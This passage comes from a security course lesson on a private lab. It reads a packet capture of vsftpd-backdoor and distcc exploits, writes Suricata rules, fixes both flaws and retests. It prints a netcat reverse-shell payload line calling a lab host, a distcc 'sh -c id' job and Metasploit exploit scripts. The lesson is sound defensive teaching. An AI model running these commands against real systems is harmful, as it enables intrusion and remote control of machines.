6. Why did the lesson replace the module's default payload, and where did it learn what the default would have done?

## What the run leaves behind

### The problem

Imani Walker defends the lab network. Nobody told her about Jordan's test. All she has is what the target recorded about itself and a copy of the traffic. Could she tell what happened, and could she write something that tells her next time, without waiting for a person to look?

### Traces on the target

Look again at the three commands the first script ran through its session.

`ps` showed a process `nc 10.66.6.101 4444` owned by root. Its parent, process 4672, is also the parent of the `vsftpd` process that served the connection. `netstat` showed what 4672 is: a program named `sh` listening on TCP port 6200. A shell that holds a listening socket, sitting under an FTP server, with a network tool as its child, is not something an FTP server does in normal work. A defender who lists listening ports and their owning programs on a schedule, and compares the list with yesterday's, sees port 6200 appear.

`tail` on the FTP server's own log showed three lines, each saying only `CONNECT: Client "10.66.6.101"`. No user name, no failed login, no command. The service that was abused wrote almost nothing about it. That is common: a log records what its program was written to record, and a backdoor doesn't announce itself in its host's log.

So the host has evidence, a process tree and a new listening port, but a process list is a snapshot. It shows this only to someone who looks while the session is open.

### Traces on the wire

The capture has more, and it lasts. FTP, the backdoor's shell and distcc's protocol are all unencrypted, so a capture holds every byte: the trigger, the commands and their answers.

Everyone can do this part. The block below rebuilds the course's capture, the same `run.pcap` that the blocks above recorded, from text. If you made your own `run.pcap` on Kali you can copy it to your PC with VirtualBox's `guestcontrol copyfrom`, save it as `msf-run.pcap` and use it instead; your stream numbers and names will differ.

### Worked example: read the capture

Open your WSL2 Ubuntu terminal.

**Linux**

```bash
# Make this lesson's folder in your lab guest and work in it
mkdir -p ~/m22lab/msf && cd ~/m22lab/msf
# Rebuild the course's capture from text: decode base64 (-d), unpack gzip, write msf-run.pcap
base64 -d <<'B64' | gunzip > msf-run.pcap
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
l0jjya2l/x7x/62RArOfKAAA
B64
# Print its SHA-256 to compare with the value below
sha256sum msf-run.pcap
# Count its packets and show when it starts and ends, in UTC
TZ=UTC capinfos -c -a -e msf-run.pcap
```

```text
6ccb31e7f29d9f57e766cf453eab1106681f5e42e4f9e718602ad07760616383  msf-run.pcap
File name:           msf-run.pcap
Number of packets:   106
First packet time:   2026-12-05 20:54:02.799097
Last packet time:    2026-12-05 20:54:46.208251
```

The hash must be `6ccb31e7f29d9f57e766cf453eab1106681f5e42e4f9e718602ad07760616383`. If it isn't, a line of the text was lost in copying: copy the block again. The capture holds 106 packets from about 43 seconds of the lab.

Now list who opened a connection to whom, then read three of the conversations.

**Linux**

```bash
# Work in the lesson folder
cd ~/m22lab/msf
# List every connection opening (SYN set, ACK clear) in UTC: time, caller, callee; tcpdump's "reading from file" note on stderr is dropped
TZ=UTC tcpdump -n -r msf-run.pcap 'tcp[tcpflags] & (tcp-syn|tcp-ack) == tcp-syn' 2>/dev/null | awk '{print $1, $3, $4, $5}'
# List the FTP commands the client sent: seconds into the capture, stream number, command, argument
tshark -r msf-run.pcap -Y ftp.request.command -T fields -e frame.time_relative -e tcp.stream -e ftp.request.command -e ftp.request.arg
# Print stream 6 as text: everything that crossed port 6200
tshark -r msf-run.pcap -q -z follow,tcp,ascii,6
# Print stream 9 as text: the second job sent to distcc
tshark -r msf-run.pcap -q -z follow,tcp,ascii,9
```

```text
20:54:02.799097 10.66.6.101.45597 > 10.66.6.100.6200:
20:54:02.801720 10.66.6.101.33645 > 10.66.6.100.21:
20:54:07.505944 10.66.6.101.35513 > 10.66.6.100.6200:
20:54:07.508679 10.66.6.101.46431 > 10.66.6.100.21:
20:54:07.571400 10.66.6.101.43937 > 10.66.6.100.6200:
20:54:07.573744 10.66.6.101.37385 > 10.66.6.100.21:
20:54:07.590809 10.66.6.101.37255 > 10.66.6.100.6200:
20:54:07.598553 10.66.6.100.34192 > 10.66.6.101.4444:
20:54:44.136775 10.66.6.101.41463 > 10.66.6.100.3632:
20:54:46.203593 10.66.6.101.38009 > 10.66.6.100.3632:
0.078829000	1	USER	58yv
4.725719000	3	USER	T8NP
4.788056000	5	USER	W2R:)
4.789907000	5	PASS	ED8lsM

===================================================================
Follow: tcp,ascii
Filter: tcp.stream eq 6
Node 0: 10.66.6.101:37255
Node 1: 10.66.6.100:6200
3
id

	24
uid=0(root) gid=0(root)

94
mkfifo /tmp/apemo; nc 10.66.6.101 4444 0</tmp/apemo | /bin/sh >/tmp/apemo 2>&1; rm /tmp/apemo

===================================================================

===================================================================
Follow: tcp,ascii
Filter: tcp.stream eq 9
Node 0: 10.66.6.101:38009
Node 1: 10.66.6.100:3632
143
DIST00000001ARGC00000008ARGV00000002shARGV00000002-cARGV00000002idARGV00000001#ARGV00000002-cARGV00000006main.cARGV00000002-oARGV00000006main.o
23
DOTI0000000ADV3cmb4Obg

	105
DONE00000001STAT00000000SERR00000000SOUT0000002duid=1(daemon) gid=1(daemon) groups=1(daemon)
DOTO00000000
===================================================================
```

Start with the first list, ten connection openings in time order.

- Three times, Kali knocked on the target's port 6200 and then opened an FTP connection to port 21. The first pair, at 20:54:02, lines up with the script's `check`. The second, five seconds later, lines up with the automatic check at the start of `run`. The third is the exploit itself.
- A fourth connection to port 6200 followed at once, and within eight milliseconds of it the target, 10.66.6.100, opened a connection *out* to Kali's port 4444. In the whole capture that is the only connection the server started.
- The last two connections are the distcc check and the distcc run.

The FTP command list shows what made the third attempt different. The two checks logged in as `58yv` and `T8NP`, random names, and left. The exploit sent `USER W2R:)`, a random name ending in the smiley, and then a password.

Stream 6 is the backdoor's shell on port 6200. In `tshark`'s layout each piece of data follows a line with its size in bytes. A size with nothing in front of it came from the side that opened the connection, here Kali, and an indented size came from the other side. Kali sent `id`, the target answered `uid=0(root)`, and then Kali sent one long line: make a named pipe in `/tmp`, start `nc` to 10.66.6.101 port 4444, and wire a shell to it through the pipe, then delete the pipe. That line is the payload, `cmd/unix/reverse_netcat`, exactly as it crossed the network. It also explains the `nc` process on the target and the connection out to port 4444.

Stream 9 is the distcc run. The request says `DIST00000001`, then a list of arguments, and the first three are `sh`, `-c` and `id`. A real job would name a compiler there. The reply carries `uid=1(daemon)` in its output field. Stream 8, the check, has the same shape with an `echo` of a random word in place of `id`: that is the command the check ran to earn its "is vulnerable".

### Worked example: rules for what you saw

Each trace becomes one rule. The rule options are the ones from [Intrusion detection and prevention](../06_Network_defenses/06-06_ids-ips.md) (Lesson 6.6) plus two more, described here from Suricata 7.0.3's own keyword list: `depth` limits a `content` match to the first bytes of the payload and `dsize` matches on the size of the packet's payload. Bytes between pipe characters are written in hexadecimal, so `|3A 29|` is a colon and a closing parenthesis, as the run confirms: only the connection with the smiley matches.

**Linux**

```bash
# Work in the lesson folder
cd ~/m22lab/msf
# Write local.rules: one rule for each trace the two runs left on the wire
cat > local.rules <<'EOF'
alert tcp any any -> $HOME_NET 21 (msg:"NSLAB FTP user name with a smiley, the vsftpd 2.3.4 backdoor trigger"; flow:established,to_server; content:"USER "; depth:5; content:"|3A 29|"; classtype:attempted-admin; sid:1000701; rev:1;)
alert tcp any any -> $HOME_NET 6200 (msg:"NSLAB data sent to port 6200, where the vsftpd 2.3.4 backdoor opens its shell"; flow:established,to_server; dsize:>0; classtype:trojan-activity; sid:1000702; rev:1;)
alert tcp $HOME_NET any -> any any (msg:"NSLAB id output for root crossing the network in clear text"; flow:established; content:"uid=0(root)"; classtype:successful-admin; sid:1000703; rev:1;)
alert tcp any any -> $HOME_NET 3632 (msg:"NSLAB distcc job that starts a shell instead of a compiler"; flow:established,to_server; content:"DIST00000001"; depth:12; content:"ARGV00000002sh"; classtype:attempted-user; sid:1000704; rev:1;)
EOF
# Start with an empty log folder
rm -rf out && mkdir out
# Run Suricata on the capture with only these rules (-S), logs in out/ (-l), checksum checks off (-k none); its screen output goes to a file
suricata -r msf-run.pcap -S local.rules -l out/ -k none > suricata-screen.txt 2>&1
# Count the alerts by rule ID, message and destination port
jq -r 'select(.event_type == "alert") | [.alert.signature_id, .alert.signature, .dest_port] | @tsv' out/eve.json | sort | uniq -c
# Count the separate connections (flow_id) behind each rule; several alerts can come from one connection
jq -r 'select(.event_type == "alert") | [.alert.signature_id, .flow_id] | @tsv' out/eve.json | sort -u | cut -f1 | uniq -c
```

```text
      2 1000701	NSLAB FTP user name with a smiley, the vsftpd 2.3.4 backdoor trigger	21
      2 1000702	NSLAB data sent to port 6200, where the vsftpd 2.3.4 backdoor opens its shell	6200
      1 1000703	NSLAB id output for root crossing the network in clear text	37255
      1 1000703	NSLAB id output for root crossing the network in clear text	4444
      4 1000704	NSLAB distcc job that starts a shell instead of a compiler	3632
      1 1000701
      1 1000702
      2 1000703
      2 1000704
```

All four rules fired. The first table counts alert lines and the second counts separate connections, and they disagree: one FTP connection produced two alerts for rule 1000701. An alert count is not an event count. Group by `flow_id` before you tell anyone how many times something happened.

Look at what each rule depends on.

- **1000701** matches the cause: a user name with the smiley. An attacker using this backdoor can't avoid sending it, and an ordinary user name has no reason to contain `:)`.
- **1000702** matches any data sent to port 6200. It needs no knowledge of the payload, but it is tied to one port number.
- **1000703** matches a result: the text `uid=0(root)` leaving a lab machine. It fired once for the backdoor's shell, where the module itself sent `id` to confirm it had a shell, and once for the session on port 4444, where the script did. It only fires if someone asks `id` over a clear-text channel.
- **1000704** matches a distcc job whose first argument is `sh`. It fired for the check as well as the run, which is right: the check ran a shell command too.

How much of this would an off-the-shelf rule set have caught? Run the capture against the ET Open rules that [Intrusion detection and prevention](../06_Network_defenses/06-06_ids-ips.md) (Lesson 6.6) installed.

**Linux**

```bash
# Work in the lesson folder
cd ~/m22lab/msf
# Start with an empty log folder for the second run
rm -rf out-et && mkdir out-et
# Run Suricata again with its installed rule file, the ET Open set from Lesson 6.6; loading tens of thousands of rules takes a few seconds
suricata -r msf-run.pcap -l out-et/ -k none > suricata-et-screen.txt 2>&1
# Show how many rules loaded
grep -o '[0-9]* rules successfully loaded' out-et/suricata.log
# Count the alerts by rule ID, message and destination port
jq -r 'select(.event_type == "alert") | [.alert.signature_id, .alert.signature, .dest_port] | @tsv' out-et/eve.json | sort | uniq -c
```

```text
53432 rules successfully loaded
      1 2100498	GPL ATTACK_RESPONSE id check returned root	37255
      1 2100498	GPL ATTACK_RESPONSE id check returned root	4444
```

Of the 53,432 rules in the course's copy of ET Open, downloaded on November 15, 2026, one fired: `GPL ATTACK_RESPONSE id check returned root`, on the same two connections as rule 1000703. Nothing in that set alerted on the smiley, on port 6200 or on the distcc jobs. A rule set with a different date may answer differently. The general point stands either way: the stock rules caught a side effect, the tool and the script both asking `id` in clear text, and not the attack. Rules written from your own evidence covered the cause.

MITRE ATT&CK gives these steps names you can put in a finding. When a service faces the internet, using a flaw in it to get in is T1190, Exploit Public-Facing Application. Running commands through `sh` on the target is T1059.004, Unix Shell. The way the backdoor got into vsftpd in the first place, by altering software before its users received it, is T1195.002, Compromise Software Supply Chain.

### Check your understanding

7. The FTP server's log showed three `CONNECT` lines and nothing else. What does that tell you about relying on a service's own log to detect its abuse?
8. In the list of connection openings, which single line would you show a manager to prove the target was taken over, and why that one?
9. Someone triggers the vsftpd backdoor by hand and never sends `id`. Which of the lesson's rules still alert on it, and does the ET Open rule?

## The fix and the retest

### The problem

Two findings are open on NSLAB-MS2, both proven. Naledi Dlamini owns the machine. She wants them closed, and she wants to know that they are closed, which is a different thing from being told a setting was changed.

### Two causes, two kinds of fix

The two flaws have different causes, so they have different fixes.

The vsftpd flaw is tampered software. No setting removes a backdoor from a program. The real fix is to replace the program with a build whose origin you have checked. Evans's 2011 notice shows how: `gpg --verify` on the genuine archive reports a good signature from his key, and on the altered one it reports a bad signature. On a frozen practice image there is no newer package to install, so the lab does the next best thing and removes the exposure: it switches the FTP service off. ATT&CK lists the same two ideas among its mitigations for T1190: update software, and limit access to the resource over the network.

The distcc flaw is configuration. The program works as designed and was started with its door open to every address. distcc's security notes give the fix: start the server with `--allow` naming the only addresses that may send jobs, or put a firewall in front of port 3632. They add that versions since 3.0 refuse to start at all without an `--allow` option.

Whatever the fix, it isn't finished until the same test that proved the flaw has been repeated and has failed. [Exploitation fundamentals](22-04_exploitation.md) (Lesson 22.4) called this testing the fix without changing the question. The scripts from the last section are that question.

### Worked example: a fix that doesn't work, then two that do

Work at the target's own console window. Log in with the account Rapid7's Metasploitable 2 page gives; `sudo` asks for the same password once.

The obvious first move for distcc is its settings file, which has a line for allowed networks.

**Linux**

```bash
# Set the allowed networks in distcc's settings file to this machine only
sudo sed -i 's/^ALLOWEDNETS=.*/ALLOWEDNETS=127.0.0.1/' /etc/default/distcc
# Show the line you changed
grep ^ALLOWEDNETS /etc/default/distcc
# Ask the service script to restart the daemon
sudo /etc/init.d/distcc restart
```

On the course's target, `grep` printed `ALLOWEDNETS=127.0.0.1` and the restart printed one word: `hah!`. Back on Kali, ask the module's check whether anything changed.

**Linux**

```bash
# Work in the lesson folder
cd ~/m22lab/msf
# Ask the module's check again; -x runs console commands given on the command line, separated by semicolons
msfconsole -q -x "use exploit/unix/misc/distcc_exec; set RHOSTS 10.66.6.100; check; exit"
```

```text
[*] No payload configured, defaulting to cmd/unix/reverse_bash
RHOSTS => 10.66.6.100
[+] 10.66.6.100:3632 - The target is vulnerable. Remote code execution via distcc confirmed
```

Still vulnerable. The file changed and the weakness didn't. The reason is in the service script, which the course read through the root session: on this image, `/etc/init.d/distcc` ignores the settings file, starts the server with `--allow 0.0.0.0/0` written into the script itself, and answers `restart` by printing that word. The image's builders did it on purpose. The lesson it teaches is real: a changed setting proves nothing until the test is rerun.

So stop the server and start it by hand with the option the notes name, then switch the FTP service off. On this image a program called xinetd listens on port 21 and starts vsftpd for each connection, and its file for the service has a `disable` line.

**Linux**

```bash
# Stop every distccd process
sudo killall distccd
# Start it again, accepting jobs from this machine only
sudo distccd --daemon --user daemon --allow 127.0.0.1
# Switch the FTP service off in xinetd's file for it
sudo sed -i 's/disable *= no/disable = yes/' /etc/xinetd.d/vsftpd
# Restart xinetd so it rereads its files
sudo /etc/init.d/xinetd restart
# Show what listens on the three ports now
sudo netstat -tlnp | grep -E ':21 |:3632 |:6200 '
```

On the course's target, xinetd reported stopping and starting, each with `[ OK ]`, and `netstat` printed a single line: `distccd` listening on port 3632. Nothing listened on 21 or 6200.

Now the retest, from Kali, with the same modules and the same payloads.

**Linux**

```bash
# Work in the lesson folder
cd ~/m22lab/msf
# Write verify.rc: scan the three ports again, then repeat both checks and both runs
cat > verify.rc <<'RC'
workspace nslab
db_nmap -sV -n -p 21,3632,6200 10.66.6.100
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 10.66.6.100
set PAYLOAD cmd/unix/reverse_netcat
set LHOST 10.66.6.101
check
run -z
use exploit/unix/misc/distcc_exec
set RHOSTS 10.66.6.100
check
set PAYLOAD cmd/unix/generic
set CMD id
run
sessions -l
exit
RC
# Run the script
msfconsole -q -r verify.rc
```

```text
[*] Processing verify.rc for ERB directives.
resource (verify.rc)> workspace nslab
[*] Workspace: nslab
resource (verify.rc)> db_nmap -sV -n -p 21,3632,6200 10.66.6.100
[*] Nmap: Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-05 15:56 -0500
[*] Nmap: Nmap scan report for 10.66.6.100
[*] Nmap: Host is up (0.00069s latency).
[*] Nmap: PORT     STATE  SERVICE  VERSION
[*] Nmap: 21/tcp   closed ftp
[*] Nmap: 3632/tcp open   distccd?
[*] Nmap: 6200/tcp closed lm-x
[*] Nmap: MAC Address: 00:0C:29:FA:DD:2A (VMware)
[*] Nmap: Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
[*] Nmap: Nmap done: 1 IP address (1 host up) scanned in 6.35 seconds
/usr/share/metasploit-framework/vendor/bundle/ruby/3.3.0/gems/recog-3.1.29/lib/recog/fingerprint/regexp_factory.rb:34: warning: nested repeat operator '+' and '?' was replaced with '*' in regular expression
resource (verify.rc)> use exploit/unix/ftp/vsftpd_234_backdoor
[*] Using configured payload cmd/linux/http/x86/meterpreter_reverse_tcp
resource (verify.rc)> set RHOSTS 10.66.6.100
RHOSTS => 10.66.6.100
resource (verify.rc)> set PAYLOAD cmd/unix/reverse_netcat
PAYLOAD => cmd/unix/reverse_netcat
resource (verify.rc)> set LHOST 10.66.6.101
LHOST => 10.66.6.101
resource (verify.rc)> check
[-] 10.66.6.100:21 - Exploit failed [unreachable]: Rex::ConnectionRefused The connection was refused by the remote host (10.66.6.100:21).
[-] 10.66.6.100:21 - Check failed: The state could not be determined.
resource (verify.rc)> run -z
[*] Started reverse TCP handler on 10.66.6.101:4444
[*] 10.66.6.100:21 - Running automatic check ("set AutoCheck false" to disable)
[-] 10.66.6.100:21 - Exploit failed [unreachable]: Rex::ConnectionRefused The connection was refused by the remote host (10.66.6.100:21).
[*] Exploit completed, but no session was created.
resource (verify.rc)> use exploit/unix/misc/distcc_exec
[*] No payload configured, defaulting to cmd/unix/reverse_bash
resource (verify.rc)> set RHOSTS 10.66.6.100
RHOSTS => 10.66.6.100
resource (verify.rc)> check
[-] 10.66.6.100:3632 - Exploit failed [disconnected]: Errno::ECONNRESET Connection reset by peer
[-] 10.66.6.100:3632 - Check failed: The state could not be determined.
resource (verify.rc)> set PAYLOAD cmd/unix/generic
PAYLOAD => cmd/unix/generic
resource (verify.rc)> set CMD id
CMD => id
resource (verify.rc)> run
[-] 10.66.6.100:3632 - Exploit failed [disconnected]: Errno::ECONNRESET Connection reset by peer
[*] Exploit completed, but no session was created.
resource (verify.rc)> sessions -l

Active sessions
===============

No active sessions.

resource (verify.rc)> exit
```

Read the retest in three parts.

- **Nmap** reports port 21 closed and port 6200 closed. Port 3632 is still open: distccd is running, as it should be for anyone who uses it from the machine itself.
- **vsftpd:** the check could not connect, so its answer is `The state could not be determined`, the Unknown code. `run` started its handler, repeated the check, got the same refusal and stopped. No session.
- **distcc:** the connection was reset by the target. The check again says the state could not be determined, and `run` with `id` printed no output. No session.

Two cautions come out of that output. First, an open port is not a vulnerable service: 3632 answers, and the flaw is closed. A scanner that reports by port number alone would get this wrong in one direction, and a tester who stops at "port closed" without asking why would get it wrong in the other. Second, Unknown is not Safe. The module is telling you it couldn't decide. What closes the finding is the evidence together: the port states, the settings you changed, and the same run failing where it succeeded minutes earlier.

The retest also shows the limits of this fix. It is a change made by hand on a running machine: the service script still has the open option written into it, so the next boot would start distccd open again. On a real server the fix goes where the next start will read it, and the retest is repeated after a restart.

Finish the lab the way the scope says. Shut Kali down normally. The target ignores VirtualBox's power button, so power it off and restore its clean snapshot from PowerShell on your PC, as the setup page shows. Restoring the snapshot also throws away the fix, which is what you want from a practice target: the next lab starts from the same known state.

### Check your understanding

10. Why can't a configuration change fix the vsftpd finding, and what did the lab do in place of a real fix?
11. After the first distcc "fix" the settings file was correct. What showed that the machine was still vulnerable, and what does that say about closing a finding?
12. In the retest, both checks answered that the state could not be determined. Why is that not the same as Safe, and what else did the lesson use to close the findings?

## Common mistakes

**Running a module on its defaults.** The default payload for the first module would have started a web server on Kali and placed a program on the target. Read `show options` and the payload line, and set what you mean, before every `run`.

**Treating `check` as a free look.** A check that answers Vulnerable has used the flaw. The distcc check ran a command on the target. Checks need the same authorization as the exploit.

**Counting alerts as attacks.** One FTP connection raised two alerts for one rule. Group alerts by `flow_id`, or by source, destination and time, before reporting a number.

**Calling a finding closed because a setting changed.** The settings file said 127.0.0.1 and the check still said vulnerable. A fix is closed by the retest, with the same module and payload that proved the flaw, and Unknown is not a pass.

**Leaving the lab standing.** A session left open, a target left running, or a cable plugged back in while the target is up turns a practice machine into a risk. Kill sessions, power the target off, restore the snapshot.

## Try it

This exercise takes about 35 minutes. Parts 1 to 3 run in WSL2 Ubuntu in `~/m22lab/msf` and need `msf-run.pcap` from the worked example; if it is missing, rerun the block that rebuilds it. Nothing in them needs sudo or the network. Part 4 is optional and needs the two lab VMs.

**Part 1: Read the session off the wire**

Purpose: see how much of an attacker's session a defender can recover from a capture when the channel is unencrypted.

Do: print the connection the target opened back to port 4444.

**Linux**

```bash
# Work in the lesson folder
cd ~/m22lab/msf
# Print stream 7 as text: the connection the target opened back to port 4444
tshark -r msf-run.pcap -q -z follow,tcp,ascii,7
```

```text
===================================================================
Follow: tcp,ascii
Filter: tcp.stream eq 7
Node 0: 10.66.6.100:34192
Node 1: 10.66.6.101:4444
	18
echo QVt7ta8aFZBa

13
QVt7ta8aFZBa

	3
id

24
uid=0(root) gid=0(root)

	47
ps -ef | grep -E 'vsftpd|nc 10' | grep -v grep

123
nobody    4673  4672  0 15:54 ?        00:00:00 vsftpd
root      4676  4672  0 15:54 ?        00:00:00 nc 10.66.6.101 4444

	38
netstat -tlnp | grep -E ':21 |:6200 '

194
tcp        0      0 0.0.0.0:21              0.0.0.0:*               LISTEN      4369/xinetd
tcp        0      0 0.0.0.0:6200            0.0.0.0:*               LISTEN      4672/sh

	30
tail -n 3 /var/log/vsftpd.log

198
Sat Dec  5 15:54:02 2026 [pid 4669] CONNECT: Client "10.66.6.101"
Sat Dec  5 15:54:07 2026 [pid 4671] CONNECT: Client "10.66.6.101"
